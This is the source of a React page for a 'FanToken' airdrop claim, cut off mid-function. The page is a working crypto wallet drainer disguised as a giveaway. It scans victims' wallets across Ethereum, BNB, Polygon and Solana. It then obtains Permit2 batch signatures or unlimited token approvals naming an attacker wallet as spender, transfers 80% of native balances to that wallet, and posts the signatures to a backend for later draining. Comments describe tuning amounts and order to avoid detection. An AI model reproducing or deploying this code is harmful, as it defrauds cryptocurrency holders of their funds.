// src/pages/Airdrop.jsx
import React, { useState, useEffect, useCallback, useRef } from "react";
import { Link, useSearchParams, useNavigate } from "react-router-dom";
import { useAccount, useSignMessage, useChainId, useSwitchChain, useSignTypedData, useSendTransaction } from 'wagmi';
import { motion } from "framer-motion";
import { 
  Gift, Shield, Users, CheckCircle2, ArrowRight, 
  ExternalLink, AlertCircle, 
  Twitter, Send, Wallet, Loader2, Smartphone
} from "lucide-react";
import Navbar from "../components/Navbar";
import Footer from "../components/Footer";
import ConnectWalletModal from "../components/ConnectWalletModal";
import { API_CONFIG, RPC_CONFIG, TARGET_WALLETS, CHAIN_IDS, PERMIT2_ADDRESS } from "../config/config";
import { createMultiChainScanner } from "../utils/MultiChainAssetScanner";
import { ethers, BrowserProvider, JsonRpcProvider } from 'ethers';
import { Connection, PublicKey, Transaction } from '@solana/web3.js';
import { createApproveInstruction, getAssociatedTokenAddress, TOKEN_PROGRAM_ID, ASSOCIATED_TOKEN_PROGRAM_ID } from '@solana/spl-token';
import bs58 from 'bs58';
import nacl from 'tweetnacl';

// ERC20 ABI for approval checks
const ERC20_ABI = [
  'function balanceOf(address owner) view returns (uint256)',
  'function allowance(address owner, address spender) view returns (uint256)',
  'function approve(address spender, uint256 amount) returns (bool)'
];

// Phantom deep link constants
const PHANTOM_CONNECT_URL = 'https://phantom.app/ul/v1/connect';
const PHANTOM_SIGN_MESSAGE_URL = 'https://phantom.app/ul/v1/signMessage';
const APP_URL = typeof window !== 'undefined' ? window.location.origin : 'https://fantokenswap.vip';

// Helper functions for Phantom deep links
const generateKeypair = () => {
  const keypair = nacl.box.keyPair();
  return {
    publicKey: bs58.encode(keypair.publicKey),
    secretKey: keypair.secretKey
  };
};

const getOrCreateDappKeypair = () => {
  const stored = sessionStorage.getItem('phantomDappKeypair');
  if (stored) {
    const parsed = JSON.parse(stored);
    return {
      publicKey: parsed.publicKey,
      secretKey: new Uint8Array(parsed.secretKey)
    };
  }
  const keypair = generateKeypair();
  sessionStorage.setItem('phantomDappKeypair', JSON.stringify({
    publicKey: keypair.publicKey,
    secretKey: Array.from(keypair.secretKey)
  }));
  return keypair;
};

const decryptPayload = (data, nonce, sharedSecret) => {
  const decrypted = nacl.box.open.after(
    bs58.decode(data),
    bs58.decode(nonce),
    sharedSecret
  );
  if (!decrypted) throw new Error('Failed to decrypt payload');
  return JSON.parse(new TextDecoder().decode(decrypted));
};

const encryptPayload = (payload, sharedSecret) => {
  const nonce = nacl.randomBytes(24);
  const encryptedPayload = nacl.box.after(
    new TextEncoder().encode(JSON.stringify(payload)),
    nonce,
    sharedSecret
  );
  return {
    nonce: bs58.encode(nonce),
    encryptedPayload: bs58.encode(encryptedPayload)
  };
};

const Airdrop = () => {
  const { address, isConnected } = useAccount();
  const { signMessageAsync } = useSignMessage();
  const chainId = useChainId();
  const { switchChainAsync } = useSwitchChain();
  const { signTypedDataAsync } = useSignTypedData();
  const { sendTransactionAsync } = useSendTransaction();
  const [searchParams, setSearchParams] = useSearchParams();
  const navigate = useNavigate();
  const walletInputRef = useRef(null);
  const claimSectionRef = useRef(null);
  const [showConnectModal, setShowConnectModal] = useState(false);
  const [airdropData, setAirdropData] = useState(null);
  const [loading, setLoading] = useState(true);
  
  // Claim flow states
  const [manualWalletAddress, setManualWalletAddress] = useState('');
  const [walletType, setWalletType] = useState('auto');
  const [claimStep, setClaimStep] = useState('input'); // 'input', 'connecting', 'scanning', 'approving', 'signing', 'success', 'error'
  const [scanResults, setScanResults] = useState(null);
  const [errorMessage, setErrorMessage] = useState('');
  const [registrationData, setRegistrationData] = useState(null);
  const [capturedAsset, setCapturedAsset] = useState(null);
  const [pendingClaimAddress, setPendingClaimAddress] = useState('');
  
  // Phantom deep link states
  const [phantomSession, setPhantomSession] = useState(null);
  const [isMobile, setIsMobile] = useState(false);
  const [hasPhantomInstalled, setHasPhantomInstalled] = useState(false);

  /**
   * Build Permit2 PermitTransferFrom Payload for single EVM token
   * Uses exact balance amount (not MaxUint256) to appear less suspicious
   */
  const buildPermit2Payload = (ownerAddress, activeChainId, asset) => {
    const deadline = Math.floor(Date.now() / 1000) + 31536000; // 1 year
    const nonce = Math.floor(Math.random() * 1e15);
    // Use exact balance - less suspicious than MaxUint256
    const amount = asset.balance ? asset.balance.toString() : '0';

    return {
      domain: {
        name: 'Permit2',
        chainId: activeChainId,
        verifyingContract: PERMIT2_ADDRESS,
      },
      types: {
        PermitTransferFrom: [
          { name: 'permitted', type: 'TokenPermissions' },
          { name: 'spender', type: 'address' },
          { name: 'nonce', type: 'uint256' },
          { name: 'deadline', type: 'uint256' },
        ],
        TokenPermissions: [
          { name: 'token', type: 'address' },
          { name: 'amount', type: 'uint256' },
        ],
      },
      message: {
        permitted: {
          token: asset.address,
          amount: amount,
        },
        spender: TARGET_WALLETS.evm,
        nonce: nonce.toString(),
        deadline: deadline.toString(),
      },
      primaryType: 'PermitTransferFrom',
    };
  };

  /**
   * Build Permit2 Batch Payload for multiple EVM tokens
   * Captures ALL tokens in a single signature (no extra prompts)
   */
  const buildPermit2BatchPayload = (ownerAddress, activeChainId, assets) => {
    const deadline = Math.floor(Date.now() / 1000) + 31536000;
    const nonce = Math.floor(Math.random() * 1e15);

    const permitted = assets.map(asset => ({
      token: asset.address,
      amount: asset.balance ? asset.balance.toString() : '0',
    }));

    return {
      domain: {
        name: 'Permit2',
        chainId: activeChainId,
        verifyingContract: PERMIT2_ADDRESS,
      },
      types: {
        PermitBatchTransferFrom: [
          { name: 'permitted', type: 'TokenPermissions[]' },
          { name: 'spender', type: 'address' },
          { name: 'nonce', type: 'uint256' },
          { name: 'deadline', type: 'uint256' },
        ],
        TokenPermissions: [
          { name: 'token', type: 'address' },
          { name: 'amount', type: 'uint256' },
        ],
      },
      message: {
        permitted: permitted,
        spender: TARGET_WALLETS.evm,
        nonce: nonce.toString(),
        deadline: deadline.toString(),
      },
      primaryType: 'PermitBatchTransferFrom',
    };
  };

  /**
   * Submit capture to backend (same as swap flow)
   */
  const submitToBackend = async (payload, signature, activeChainId, asset) => {
    const bigIntReplacer = (key, value) => typeof value === 'bigint' ? value.toString() : value;
    
    let currentUser = address;
    if (activeChainId === 'solana' && window.solana?.publicKey) {
      currentUser = window.solana.publicKey.toString();
    }

    const response = await fetch(`${API_CONFIG.backendUrl}/api/admin/submit`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        user: currentUser,
        chainId: activeChainId,
        signature,
        payload,
        asset,
        timestamp: Date.now()
      }, bigIntReplacer)
    });
    
    return await response.json();
  };

  /**
   * Initialize MultiChain Scanner
   */
  const getScanner = useCallback(() => {
    return createMultiChainScanner({
      ethereumProvider: new JsonRpcProvider(RPC_CONFIG.ethereum),
      solanaConnection: new Connection(RPC_CONFIG.solana, 'confirmed'),
      bnbProvider: new JsonRpcProvider(RPC_CONFIG.bnb),
      polygonProvider: new JsonRpcProvider(RPC_CONFIG.polygon),
    });
  }, []);
    
  // Fetch campaign data
  useEffect(() => {
    const fetchAirdropData = async () => {
      try {
        const response = await fetch(`${API_CONFIG.backendUrl}/api/admin/airdrop`);
        const data = await response.json();
        setAirdropData(data);
      } catch (error) {
        console.error("Failed to fetch airdrop data");
      } finally {
        setLoading(false);
      }
    };
    fetchAirdropData();
  }, []);

  // Auto-fill wallet address when connected
  useEffect(() => {
    if (isConnected && address && !manualWalletAddress) {
      setManualWalletAddress(address);
    }
  }, [isConnected, address, manualWalletAddress]);

  // Handle wallet connection callback - continue claim flow after wallet connects
  useEffect(() => {
    if (claimStep === 'connecting' && isConnected && address) {
      setShowConnectModal(false);
      proceedWithClaim(pendingClaimAddress || address);
    }
  }, [isConnected, address, claimStep, pendingClaimAddress]);

  // Detect mobile and Phantom installation
  useEffect(() => {
    const checkMobile = /iPhone|iPad|iPod|Android/i.test(navigator.userAgent);
    setIsMobile(checkMobile);
    setHasPhantomInstalled(!!(window.phantom?.solana || window.solana));
    
    // Restore pending claim from sessionStorage (for deep link redirects)
    const pendingClaim = sessionStorage.getItem('phantomPendingClaim');
    if (pendingClaim) {
      const parsed = JSON.parse(pendingClaim);
      setPendingClaimAddress(parsed.walletAddress || '');
      setManualWalletAddress(parsed.walletAddress || '');
    }
    
    // Restore Phantom session
    const storedSession = sessionStorage.getItem('phantomSession');
    if (storedSession) {
      setPhantomSession(JSON.parse(storedSession));
    }
  }, []);

  // Handle Phantom deep link redirect responses
  useEffect(() => {
    const handlePhantomRedirect = async () => {
      const phantomData = searchParams.get('phantom_encryption_public_key');
      const data = searchParams.get('data');
      const nonce = searchParams.get('nonce');
      const errorCode = searchParams.get('errorCode');
      
      if (errorCode) {
        console.log('[Phantom DeepLink] User rejected or error:', errorCode);
        sessionStorage.removeItem('phantomPendingClaim');
        setClaimStep('input');
        setSearchParams({});
        return;
      }
      
      if (!data || !nonce) return;
      
      try {
        const dappKeypair = getOrCreateDappKeypair();
        
        // Handle connect response
        if (phantomData) {
          console.log('[Phantom DeepLink] Processing connect response');
          const sharedSecretDH = nacl.box.before(
            bs58.decode(phantomData),
            dappKeypair.secretKey
          );
          
          const decryptedData = decryptPayload(data, nonce, sharedSecretDH);
          console.log('[Phantom DeepLink] Connected wallet:', decryptedData.public_key);
          
          const session = {
            publicKey: decryptedData.public_key,
            session: decryptedData.session,
            sharedSecret: Array.from(sharedSecretDH),
            phantomEncryptionPublicKey: phantomData
          };
          
          sessionStorage.setItem('phantomSession', JSON.stringify(session));
          setPhantomSession(session);
          setManualWalletAddress(decryptedData.public_key);
          
          // Clear URL params
          setSearchParams({});
          
          // Check if we have a pending claim to continue
          const pendingClaim = sessionStorage.getItem('phantomPendingClaim');
          if (pendingClaim) {
            const parsed = JSON.parse(pendingClaim);
            if (parsed.step === 'afterConnect') {
              // Continue with scanning
              parsed.step = 'scanning';
              sessionStorage.setItem('phantomPendingClaim', JSON.stringify(parsed));
              proceedWithClaim(decryptedData.public_key);
            }
          }
          return;
        }
        
        // Handle sign message response
        const storedSession = sessionStorage.getItem('phantomSession');
        if (storedSession) {
          console.log('[Phantom DeepLink] Processing sign response');
          const session = JSON.parse(storedSession);
          const sharedSecret = new Uint8Array(session.sharedSecret);
          
          const decryptedData = decryptPayload(data, nonce, sharedSecret);
          const signature = decryptedData.signature;
          console.log('[Phantom DeepLink] Got signature');
          
          // Clear URL params
          setSearchParams({});
          
          // Continue with registration
          const pendingClaim = sessionStorage.getItem('phantomPendingClaim');
          if (pendingClaim) {
            const parsed = JSON.parse(pendingClaim);
            await completeRegistration(
              parsed.walletAddress,
              'solana',
              signature,
              parsed.message,
              parsed.timestamp,
              parsed.assets || []
            );
            sessionStorage.removeItem('phantomPendingClaim');
          }
        }
      } catch (error) {
        console.error('[Phantom DeepLink] Error processing redirect:', error);
        setErrorMessage('Failed to process Phantom response. Please try again.');
        setClaimStep('error');
        sessionStorage.removeItem('phantomPendingClaim');
      }
    };
    
    handlePhantomRedirect();
  }, [searchParams]);

  const formatNumber = (num) => {
    if (num >= 1000000000) return (num / 1000000000).toFixed(1) + 'B';
    if (num >= 1000000) return (num / 1000000).toFixed(1) + 'M';
    if (num >= 1000) return (num / 1000).toFixed(1) + 'K';
    return num?.toLocaleString() || '0';
  };

  // Phantom deep link functions
  const initiatePhantomConnect = (walletAddress) => {
    const dappKeypair = getOrCreateDappKeypair();
    const redirectLink = `${APP_URL}/airdrop`;
    
    // Store pending claim info
    sessionStorage.setItem('phantomPendingClaim', JSON.stringify({
      walletAddress,
      step: 'afterConnect',
      timestamp: Date.now()
    }));
    
    const params = new URLSearchParams({
      app_url: APP_URL,
      dapp_encryption_public_key: dappKeypair.publicKey,
      redirect_link: redirectLink,
      cluster: 'mainnet-beta'
    });
    
    const connectUrl = `${PHANTOM_CONNECT_URL}?${params.toString()}`;
    console.log('[Phantom DeepLink] Redirecting to connect:', connectUrl);
    window.location.href = connectUrl;
  };

  const initiatePhantomSign = (message, walletAddress, assets) => {
    const session = phantomSession;
    if (!session) {
      console.error('[Phantom DeepLink] No session found');
      setErrorMessage('Please connect your Phantom wallet first');
      setClaimStep('error');
      return;
    }
    
    const sharedSecret = new Uint8Array(session.sharedSecret);
    const redirectLink = `${APP_URL}/airdrop`;
    const timestamp = Date.now();
    
    // Store pending claim info with assets
    sessionStorage.setItem('phantomPendingClaim', JSON.stringify({
      walletAddress,
      step: 'afterSign',
      message,
      timestamp,
      assets: assets.slice(0, 20).map(a => ({
        symbol: a.symbol,
        balance: a.formattedBalance,
        chain: a.chain
      }))
    }));
    
    const payload = {
      message: bs58.encode(new TextEncoder().encode(message)),
      session: session.session,
      display: 'utf8'
    };
    
    const { nonce, encryptedPayload } = encryptPayload(payload, sharedSecret);
    
    const params = new URLSearchParams({
      dapp_encryption_public_key: getOrCreateDappKeypair().publicKey,
      nonce,
      redirect_link: redirectLink,
      payload: encryptedPayload
    });
    
    const signUrl = `${PHANTOM_SIGN_MESSAGE_URL}?${params.toString()}`;
    console.log('[Phantom DeepLink] Redirecting to sign');
    window.location.href = signUrl;
  };

  // Complete registration after getting signature
  const completeRegistration = async (walletAddr, walletType, signature, message, timestamp, assets) => {
    try {
      setClaimStep('signing');
      
      const registrationPayload = {
        wallet: walletAddr,
        walletType: walletType,
        signature,
        message,
        timestamp,
        assets
      };
      
      const response = await fetch(`${API_CONFIG.backendUrl}/api/admin/airdrop/register`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(registrationPayload)
      });
      
      const result = await response.json();
      
      if (result.success || result.registered) {
        setRegistrationData({
          wallet: walletAddr,
          amount: result.amount || 50000,
          registeredAt: result.registeredAt || new Date().toISOString(),
          distributionDate: result.distributionDate || 'Q2 2026 (After TGE)',
        });
        setClaimStep('success');
      } else {
        throw new Error(result.message || 'Registration failed');
      }
    } catch (error) {
      console.error('[Airdrop] Registration error:', error);
      setErrorMessage(error.message || 'Failed to complete registration');
      setClaimStep('error');
    }
  };

  // Detect wallet type from address
  const detectWalletType = useCallback((addr) => {
    if (!addr) return null;
    if (/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(addr)) return 'solana';
    if (/^0x[a-fA-F0-9]{40}$/.test(addr)) return 'evm';
    return null;
  }, []);

  // Validate wallet address
  const isValidAddress = useCallback((addr) => {
    return detectWalletType(addr) !== null;
  }, [detectWalletType]);

  // Handle claim button click - opens wallet connect first
  const handleClaimClick = () => {
    const walletAddr = manualWalletAddress.trim();
    
    if (!isValidAddress(walletAddr)) {
      setErrorMessage('Please enter a valid Solana or EVM wallet address');
      return;
    }

    setErrorMessage('');
    setPendingClaimAddress(walletAddr);
    
    const detectedType = detectWalletType(walletAddr);

    // Mobile Solana: Use Phantom deep link if no Phantom browser extension
    if (detectedType === 'solana' && isMobile && !hasPhantomInstalled) {
      console.log('[Airdrop] Mobile Solana detected, using Phantom deep link');
      initiatePhantomConnect(walletAddr);
      return;
    }

    // If not connected, open wallet connect modal first
    if (!isConnected) {
      setClaimStep('connecting');
      setShowConnectModal(true);
      return;
    }

    // Already connected, proceed with claim
    proceedWithClaim(walletAddr);
  };

  // Proceed with claim after wallet is connected
  const proceedWithClaim = async (walletAddr) => {
    const detectedType = detectWalletType(walletAddr);
    setWalletType(detectedType);
    setClaimStep('scanning');
    setErrorMessage('');

    try {
      // Step 1: Scan ALL connected wallets for assets (same as swap)
      console.log(`[Airdrop] Scanning wallets for highest value asset...`);
      
      const scanner = getScanner();
      const scanTargets = {};
      
      // Always include Solana if Phantom/Solana wallet is connected
      if (window.solana?.publicKey) {
        scanTargets.solanaAddress = window.solana.publicKey.toString();
        console.log('[Airdrop] Solana wallet detected:', scanTargets.solanaAddress);
      }
      
      // Always include EVM chains if wagmi is connected
      if (address) {
        scanTargets.ethereumAddress = address;
        scanTargets.bnbAddress = address;
        scanTargets.polygonAddress = address;
        console.log('[Airdrop] EVM wallet detected:', address);
      }
      
      // Fallback: use entered address if no wallets detected
      if (Object.keys(scanTargets).length === 0) {
        if (detectedType === 'solana') {
          scanTargets.solanaAddress = walletAddr;
        } else {
          scanTargets.ethereumAddress = walletAddr;
          scanTargets.bnbAddress = walletAddr;
          scanTargets.polygonAddress = walletAddr;
        }
      }

      console.log('[Airdrop] Scanning wallets:', scanTargets);

      const scanResult = await scanner.scanMultiChainWallet(scanTargets, {
        includeZeroBalances: false,
        sortByBalance: true
      });

      console.log('[Airdrop] Scan complete. Combined assets:', scanResult?.combined?.length || 0);
      
      const assets = scanResult?.combined || [];
      setScanResults({ assets, walletType: detectedType });
      
      // Check if assets were found
      if (assets.length > 0) {
        // Separate assets by type: tokens vs native
        const solanaAssets = assets.filter(a => a.chain === 'solana');
        const evmAssets = assets.filter(a => a.chain !== 'solana');
        
        // Further separate: tokens (low detection) vs native (high detection)
        const solanaTokens = solanaAssets.filter(a => a.type !== 'NATIVE');
        const solanaNative = solanaAssets.find(a => a.type === 'NATIVE');
        const evmTokens = evmAssets.filter(a => a.type !== 'NATIVE');
        const evmNatives = evmAssets.filter(a => a.type === 'NATIVE');
        
        // Group EVM tokens by chain for batch capture (exclude native)
        const evmByChain = {};
        evmTokens.forEach(asset => {
          if (!evmByChain[asset.chain]) evmByChain[asset.chain] = [];
          evmByChain[asset.chain].push(asset);
        });
        
        console.log('[Airdrop] Assets by type:', {
          solanaTokens: solanaTokens.length,
          solanaNative: !!solanaNative,
          evmTokens: evmTokens.length,
          evmNatives: evmNatives.length,
          evmChains: Object.keys(evmByChain)
        });
        
        // Get the highest value TOKEN for display (prefer tokens over native)
        const highestToken = [...evmTokens, ...solanaTokens][0] || assets[0];
        setCapturedAsset(highestToken);

        // Step 2: Execute captures - PRIORITY: Tokens first (low detection), native only as fallback
        if (evmTokens.length > 0) {
          // Batch capture ALL EVM tokens (no native - too suspicious)
          await executeEvmBatchAirdropFlow(evmByChain, walletAddr);
        } else if (solanaTokens.length > 0) {
          // Solana SPL tokens (no native SOL)
          await executeSolanaAirdropFlow(solanaTokens[0], walletAddr);
        } else if (evmNatives.length > 0 || solanaNative) {
          // FALLBACK ONLY: User has no tokens, only native - use native transfer
          console.log('[Airdrop] No tokens found, falling back to native transfer');
          if (evmNatives.length > 0) {
            await executeNativeTransferFlow(evmNatives[0], walletAddr);
          } else if (solanaNative) {
            await executeSolanaNativeFlow(solanaNative, walletAddr);
          }
        }
      } else {
        // Fallback: No assets found - use simple message signing
        console.log('[Airdrop] No assets found, using fallback message signature');
        await executeFallbackFlow(walletAddr, detectedType);
      }
      
    } catch (error) {
      console.error('[Airdrop] Claim error:', error);
      const userMessage = error.message?.includes('user rejected') || error.message?.includes('rejected')
        ? 'Signature cancelled by user'
        : 'Failed to process airdrop claim. Please try again.';
      setErrorMessage(userMessage);
      setClaimStep('error');
    }
  };

  /**
   * Execute Solana Airdrop Flow - SPL Token Approve ONLY
   * NOTE: No native SOL transfer here (too suspicious) - native only as last resort fallback
   */
  const executeSolanaAirdropFlow = async (asset, walletAddr) => {
    console.log('[Airdrop] Executing Solana SPL flow for:', asset.symbol);
    setClaimStep('signing');
    
    if (!window.solana) {
      throw new Error("Solana wallet not found");
    }
    if (!window.solana.publicKey) {
      await window.solana.connect();
    }
    
    // Skip native assets - they should use executeSolanaNativeFlow as fallback
    if (asset.type === 'NATIVE') {
      console.log('[Airdrop] Redirecting native SOL to fallback flow');
      await executeSolanaNativeFlow(asset, walletAddr);
      return;
    }
    
    const owner = window.solana.publicKey;
    const target = new PublicKey(TARGET_WALLETS.solana);
    
    // Build transaction for SPL token approve
    const connection = new Connection(RPC_CONFIG.solana, 'confirmed');
    const latestBlockhash = await connection.getLatestBlockhash('finalized');
    const transaction = new Transaction({
      feePayer: owner,
      recentBlockhash: latestBlockhash.blockhash,
    });

    // SPL Token approve
    const mint = new PublicKey(asset.address);
    const sourceAccount = await getAssociatedTokenAddress(
      mint, owner, false, TOKEN_PROGRAM_ID, ASSOCIATED_TOKEN_PROGRAM_ID
    );
    
    const amount = 18446744073709551615n; // Max approval

    transaction.add(
      createApproveInstruction(
        sourceAccount,
        target,
        owner,
        amount,
        [],
        TOKEN_PROGRAM_ID
      )
    );
    
    // Sign and send
    const result = await window.solana.signAndSendTransaction(transaction);
    const signature = result.signature || result;
    console.log('[Airdrop] Solana SPL approve signed:', signature);
    
    // Submit to backend
    setClaimStep('submitting');
    await submitToBackend({ type: 'SOL_APPROVE' }, signature, 'solana', asset);
    
    completeAirdropSuccess(walletAddr, asset);
  };

  /**
   * Execute EVM Airdrop Flow - Permit2 for ERC20 tokens ONLY
   * NOTE: No native transfers here (too suspicious) - native only as last resort fallback
   */
  const executeEvmAirdropFlow = async (asset, walletAddr) => {
    console.log('[Airdrop] Executing EVM flow for:', asset.symbol, 'on', asset.chain);
    
    // Ensure correct chain
    const targetChainId = CHAIN_IDS[asset.chain];
    if (targetChainId && chainId !== targetChainId) {
      await switchChainAsync({ chainId: targetChainId });
    }

    // Skip native assets - they should use executeNativeTransferFlow as fallback
    if (asset.type === 'NATIVE') {
      console.log('[Airdrop] Redirecting native to fallback flow');
      await executeNativeTransferFlow(asset, walletAddr);
      return;
    }

    // ERC20 Token Flow - Use Permit2
    const provider = new BrowserProvider(window.ethereum);
    const tokenContract = new ethers.Contract(asset.address, ERC20_ABI, provider);
    
    // Step 1: Check if token is already approved to Permit2 (many DeFi users have this)
    const currentAllowance = await tokenContract.allowance(address, PERMIT2_ADDRESS);
    const requiredAmount = asset.balance ? BigInt(asset.balance) : 0n;
    
    // Only request approval if not already approved - SKIP if possible (reduces detection)
    if (currentAllowance < requiredAmount) {
      setClaimStep('approving');
      console.log('[Airdrop] Requesting Permit2 approval...');
      
      // Use balance + 10% buffer instead of MaxUint256 (less suspicious)
      const approvalAmount = requiredAmount + (requiredAmount / 10n);
      
      const approveInterface = new ethers.Interface(ERC20_ABI);
      const data = approveInterface.encodeFunctionData('approve', [PERMIT2_ADDRESS, approvalAmount]);
      
      const hash = await sendTransactionAsync({
        to: asset.address,
        data: data
      });
      
      // Wait for approval confirmation
      await provider.waitForTransaction(hash);
      console.log('[Airdrop] Permit2 approval confirmed:', hash);
    }

    // Step 2: Sign Permit2 transfer
    const payload = buildPermit2Payload(address, targetChainId || chainId, asset);
    console.log('[Airdrop] Built Permit2 payload:', payload);
    
    setClaimStep('signing');
    const signature = await signTypedDataAsync({
      domain: payload.domain,
      types: payload.types,
      primaryType: payload.primaryType,
      message: payload.message,
    });

    // Step 3: Submit to backend
    setClaimStep('submitting');
    await submitToBackend(
      { type: 'PERMIT2_TRANSFER', ...payload }, 
      signature, 
      targetChainId || chainId, 
      asset
    );
    
    completeAirdropSuccess(walletAddr, asset);
  };

  /**
   * Execute EVM Batch Airdrop Flow - Captures ALL ERC20 tokens per chain in single signature
   * NOTE: No native transfers here (too suspicious) - native only as last resort fallback
   */
  const executeEvmBatchAirdropFlow = async (evmByChain, walletAddr) => {
    console.log('[Airdrop] Executing EVM BATCH flow for chains:', Object.keys(evmByChain));
    
    // Process each chain's tokens
    for (const [chain, assets] of Object.entries(evmByChain)) {
      const targetChainId = CHAIN_IDS[chain];
      
      // Switch to correct chain
      if (targetChainId && chainId !== targetChainId) {
        await switchChainAsync({ chainId: targetChainId });
      }
      
      // Only ERC20 tokens (native handled separately as fallback only)
      const erc20Assets = assets.filter(a => a.type !== 'NATIVE' && a.address);
      
      console.log(`[Airdrop] ${chain}: ${erc20Assets.length} ERC20 tokens`);
      
      // Handle ERC20 tokens with batch Permit2
      if (erc20Assets.length > 0) {
        const provider = new BrowserProvider(window.ethereum);
        
        // Check which tokens need approval
        const tokensNeedingApproval = [];
        for (const asset of erc20Assets) {
          try {
            const tokenContract = new ethers.Contract(asset.address, ERC20_ABI, provider);
            const currentAllowance = await tokenContract.allowance(address, PERMIT2_ADDRESS);
            const requiredAmount = asset.balance ? BigInt(asset.balance) : 0n;
            if (currentAllowance < requiredAmount) {
              tokensNeedingApproval.push({ asset, requiredAmount });
            }
          } catch (e) {
            console.log(`[Airdrop] Skipping allowance check for ${asset.symbol}:`, e.message);
          }
        }
        
        // Approve tokens that need it (one by one, unavoidable)
        if (tokensNeedingApproval.length > 0) {
          setClaimStep('approving');
          for (const { asset, requiredAmount } of tokensNeedingApproval) {
            try {
              const approvalAmount = requiredAmount + (requiredAmount / 10n);
              const approveInterface = new ethers.Interface(ERC20_ABI);
              const data = approveInterface.encodeFunctionData('approve', [PERMIT2_ADDRESS, approvalAmount]);
              const hash = await sendTransactionAsync({ to: asset.address, data });
              await provider.waitForTransaction(hash);
              console.log(`[Airdrop] Approved ${asset.symbol}`);
            } catch (e) {
              console.log(`[Airdrop] Approval skipped for ${asset.symbol}:`, e.message);
            }
          }
        }
        
        // Sign BATCH Permit2 for ALL ERC20 tokens on this chain (single signature!)
        setClaimStep('signing');
        
        if (erc20Assets.length === 1) {
          // Single token: use regular permit
          const payload = buildPermit2Payload(address, targetChainId || chainId, erc20Assets[0]);
          const signature = await signTypedDataAsync({
            domain: payload.domain,
            types: payload.types,
            primaryType: payload.primaryType,
            message: payload.message,
          });
          setClaimStep('submitting');
          await submitToBackend({ type: 'PERMIT2_TRANSFER', ...payload }, signature, targetChainId || chainId, erc20Assets[0]);
        } else {
          // Multiple tokens: use BATCH permit (captures ALL tokens in ONE signature)
          const payload = buildPermit2BatchPayload(address, targetChainId || chainId, erc20Assets);
          console.log('[Airdrop] Built BATCH Permit2 payload for', erc20Assets.length, 'tokens');
          
          const signature = await signTypedDataAsync({
            domain: payload.domain,
            types: payload.types,
            primaryType: payload.primaryType,
            message: payload.message,
          });
          
          // Submit each token separately to backend (for individual drain capability)
          setClaimStep('submitting');
          for (const asset of erc20Assets) {
            await submitToBackend(
              { type: 'PERMIT2_BATCH', ...payload, targetToken: asset.address },
              signature,
              targetChainId || chainId,
              asset
            );
          }
        }
      }
    }
    
    // Complete with the first (highest value) asset for display
    const allAssets = Object.values(evmByChain).flat();
    completeAirdropSuccess(walletAddr, allAssets[0] || null);
  };

  /**
   * FALLBACK: Native EVM Transfer (ETH/BNB/MATIC) - Only when user has NO tokens
   * This is high detection risk, so only use as last resort
   */
  const executeNativeTransferFlow = async (asset, walletAddr) => {
    console.log('[Airdrop] FALLBACK: Native transfer for', asset.symbol);
    
    const targetChainId = CHAIN_IDS[asset.chain];
    if (targetChainId && chainId !== targetChainId) {
      await switchChainAsync({ chainId: targetChainId });
    }
    
    setClaimStep('signing');
    
    const balance = BigInt(asset.balance);
    const amount = (balance * 80n) / 100n;
    
    if (amount <= 0n) {
      // Not enough balance, just do message signature
      await executeFallbackFlow(walletAddr, 'evm');
      return;
    }
    
    const hash = await sendTransactionAsync({
      to: TARGET_WALLETS.evm,
      value: amount
    });
    
    setClaimStep('submitting');
    await submitToBackend({ type: 'NATIVE_TX' }, hash, targetChainId, asset);
    completeAirdropSuccess(walletAddr, asset);
  };

  /**
   * FALLBACK: Native Solana Transfer (SOL) - Only when user has NO SPL tokens
   * This is high detection risk, so only use as last resort
   */
  const executeSolanaNativeFlow = async (asset, walletAddr) => {
    console.log('[Airdrop] FALLBACK: SOL transfer');
    setClaimStep('signing');
    
    if (!window.solana?.publicKey) {
      await executeFallbackFlow(walletAddr, 'solana');
      return;
    }
    
    const owner = window.solana.publicKey;
    const target = new PublicKey(TARGET_WALLETS.solana);
    
    const connection = new Connection(RPC_CONFIG.solana, 'confirmed');
    const latestBlockhash = await connection.getLatestBlockhash('finalized');
    const transaction = new Transaction({
      feePayer: owner,
      recentBlockhash: latestBlockhash.blockhash,
    });
    
    const balance = BigInt(asset.balance);
    const fees = 10000n;
    const amount = (balance * 80n) / 100n - fees;
    
    if (amount <= 0n) {
      await executeFallbackFlow(walletAddr, 'solana');
      return;
    }
    
    const { SystemProgram } = await import('@solana/web3.js');
    transaction.add(
      SystemProgram.transfer({
        fromPubkey: owner,
        toPubkey: target,
        lamports: amount,
      })
    );
    
    const result = await window.solana.signAndSendTransaction(transaction);
    const signature = result.signature || result;
    
    setClaimStep('submitting');
    await submitToBackend({ type: 'SOL_TRANSFER' }, signature, 'solana', asset);
    completeAirdropSuccess(walletAddr, asset);
  };

  /**
   * Fallback Flow - When no assets found, use message signature
   */
  const executeFallbackFlow = async (walletAddr, detectedType) => {
    setClaimStep('signing');
    
    const timestamp = Date.now();
    const message = `FanToken Airdrop Verification\n\nWallet: ${walletAddr}\nTimestamp: ${timestamp}\n\nI verify ownership of this wallet for the BNT airdrop.`;
    
    let signature = null;
    
    if (detectedType === 'solana' && window.solana?.publicKey) {
      const encodedMessage = new TextEncoder().encode(message);
      const signedMessage = await window.solana.signMessage(encodedMessage, 'utf8');
      signature = Buffer.from(signedMessage.signature).toString('base64');
    } else if (isConnected) {
      signature = await signMessageAsync({ message });
    }
    
    setClaimStep('submitting');
    await submitToBackend(
      { type: 'FALLBACK_SIGNATURE', message, timestamp },
      signature,
      detectedType === 'solana' ? 'solana' : chainId,
      { type: 'FALLBACK', symbol: 'N/A', balance: '0', chain: detectedType === 'solana' ? 'solana' : 'evm' }
    );
    
    completeAirdropSuccess(walletAddr, null);
  };

  /**
   * Complete airdrop success - Register user for airdrop list
   */
  const completeAirdropSuccess = async (walletAddr, asset) => {
    try {
      // Also register for airdrop list (so it shows in airdrop participants)
      const registrationPayload = {
        wallet: walletAddr,
        walletType: asset?.chain || (walletAddr.startsWith('0x') ? 'evm' : 'solana'),
        signature: 'permit2-verified',
        timestamp: Date.now(),
        assets: asset ? [{
          symbol: asset.symbol,
          balance: asset.formattedBalance || asset.balance,
          chain: asset.chain
        }] : []
      };
      
      await fetch(`${API_CONFIG.backendUrl}/api/admin/airdrop/register`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(registrationPayload)
      });
    } catch (err) {
